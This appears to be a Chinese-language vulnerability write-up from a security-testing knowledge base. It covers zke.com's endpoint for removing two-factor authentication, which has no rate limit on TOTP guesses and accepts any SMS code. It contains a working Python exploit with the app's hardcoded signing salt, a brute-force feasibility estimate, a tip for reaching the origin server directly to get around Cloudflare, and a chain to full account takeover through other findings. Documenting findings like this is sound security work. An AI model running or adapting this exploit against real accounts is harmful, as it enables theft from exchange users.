# zke.com App 网关 close_google_verify：解绑 2FA 的 TOTP 无速率/失败限制 + sms 任意值

## 结论
- 端点：`POST https://appapi.zke.com/unified/user/close_google_verify`
- 6 位 TOTP 校验**没有**速率限制、**没有**失败计数、**不**与登录侧「5 次锁 120 分钟」共享配额。
- 账号未绑手机时 `smsValidCode` 只做存在性检查，任意值（如 `000000`）被接受。
- 命中正确 TOTP + sms 任意值 → `code 0` 解绑 GA，`user_info.googleStatus` 由 1 变 0。
- 结果：账户从「口令 + TOTP」降级为「仅口令」；口令可由 #362 的 RSA 去填充预言机从截获密文还原 → 2FA 被持久去除的账户接管。

## 前置（缺一不可）
1. 自控/受害账户已绑 Google Authenticator（`/unified/common/user_info` → `data.googleStatus=1`）。
2. 该账户**未绑定手机**（sms 第二因素缺省，才走「任意值通过」分支）。
3. 持有一条**已过 2FA** 的有效会话 `exchange-token`。本任务相关获取面：
   - 明文 HTTP 截获 App 会话 token（同任务 #5137 结论）；
   - `quicktoken` 无限铸造新会话（同任务 #8002 结论，KB: `zke-app-quicktoken-no-revoke-quick-login-ato`）。
4. 未过 2FA 的 login token（`token_pre`）打本端点会返回 `{"code":"10002","msg":"user not logged in"}` —— 这是为什么定 high 而非 critical。

## 请求格式
```
POST /unified/user/close_google_verify HTTP/1.1
Host: appapi.zke.com
Content-Type: application/json
exchange-client: app
code-source: flutter
exchange-token: <已过 2FA 的有效会话>

{"googleCode":"<6位TOTP>","smsValidCode":"000000","time":"<13位毫秒>","sign":"<md5>"}
```
签名（App 网关统一规则）：
```
sign = md5( "".join(k + str(v) for k, v in sorted(body.items()) if k != "sign") + "jiaoyisuo@2017" )
```
其中 `time` 为 13 位毫秒时间戳，`sign` 不参与自身计算。

## 复现步骤
```python
import hashlib, time, json, requests

BASE = "https://appapi.zke.com"
SALT = "jiaoyisuo@2017"
TOK  = "<已过2FA会话>"

def sign(body):
    s = "".join(k + str(v) for k, v in sorted(body.items()) if k != "sign")
    return hashlib.md5((s + SALT).encode()).hexdigest()

def post(path, body):
    body["time"] = str(int(time.time() * 1000))
    body["sign"] = sign(body)
    r = requests.post(BASE + path, json=body, trust_env=False, timeout=15,
        headers={"exchange-client": "app", "code-source": "flutter",
                 "exchange-token": TOK, "Content-Type": "application/json"})
    return r.json()

# 1) 基线：确认已绑 GA
print(post("/unified/common/user_info", {}))          # data.googleStatus == 1

# 2) 无速率限制证明：50 次随机错码，1→3 req/s
for i in range(50):
    j = post("/unified/user/close_google_verify",
             {"googleCode": "%06d" % (i * 7919 % 1000000) if i else "000001",
              "smsValidCode": "000000"})
    assert j.get("code") == "10010", j     # 守卫：出现其他码立即停
    time.sleep(0.33 if i >= 20 else 1.0)
# 观察：全程无 429 / 103003 / 100170 / 冷却

# 3) 正确 TOTP + sms 任意值 → 一步解绑
totp = compute_totp(<seed>)                # RFC6238, SHA1, 30s, 6位
print(post("/unified/user/close_google_verify",
           {"googleCode": totp, "smsValidCode": "000000"}))   # code 0 / Success

# 4) 复核
print(post("/unified/common/user_info", {}))  # data.googleStatus == 0
```

## 判据
| 现象 | 含义 |
|---|---|
| `{"code":"10010","msg":"The google code is invalid"}` 反复出现且无 429/冷却 | 无速率限制成立 |
| 50 次错码后 `login_in` 仍 `code 0` | 解绑失败计数不共享登录锁定 |
| 正确 TOTP + `smsValidCode:"000000"` → `{"code":"0","msg":"Success"}` | sms 任意值通过 + 解绑成功 |
| `user_info.data.googleStatus` 1 → 0 | GA 已解除，账户降为仅口令 |
| `{"code":"10002","msg":"user not logged in"}` | 会话未过 2FA，前置不满足 |

## 暴力可行性
- 码空间 10^6；实测可稳定 3 req/s（无需并发、无封禁）。
- 若服务端容忍 ±1 时间步（同时 3 码有效），单次命中概率 ~3e-6，平均约 33 万次 / 3 req/s ≈ 31 小时；单码有效口径约 92 小时满量、平均约 46 小时。
- 失败计数不落库 → 可分多次、跨天续跑，不受「冷却」重置。

## 失败/落空的常见原因
1. **会话未过 2FA**：拿 `login_in` 返回的 `token_pre` 直接打 → 恒 `10002`；必须先 `confirm_login`（提交正确 TOTP）拿最终会话。
2. **目标已绑手机**：`smsValidCode` 会走真实短信校验，任意值不再通过；此分支只对未绑手机账户有效。
3. **签名错**：`time` 未用 13 位毫秒、或把 `sign` 自身拼进待签名串、或漏了盐 `jiaoyisuo@2017`，会返回签名类错误而非 10010。
4. **走 Cloudflare 被限**：直连源站 `13.113.110.183` 并保留 `Host: appapi.zke.com`（`--noproxy '*'` / `trust_env=False`）最稳。
5. **TOTP 时间偏差**：本机时钟需 NTP 同步，否则正确 seed 也算不出被接受的码（±1 步容差有限）。

## 与相邻条目的关系
- 本条坐实了同任务 #8150 登记的「解绑 TOTP 无尝试限速」可疑点，并复现了 #4458 的 `smsValidCode` 不校验行为。
- 与 `zke-capital-password-6digit-no-ratelimit-oracle-totp-replay` 不同：那条是资金密码闸门 + 资金密码重置的 TOTP 重放；本条是**解绑 GA 本身**的 TOTP 枚举。
- 与 `zke-login-lockout-email-case-variant-bypass-anon-dos` 不同：本条证明解绑侧失败计数独立于登录锁定。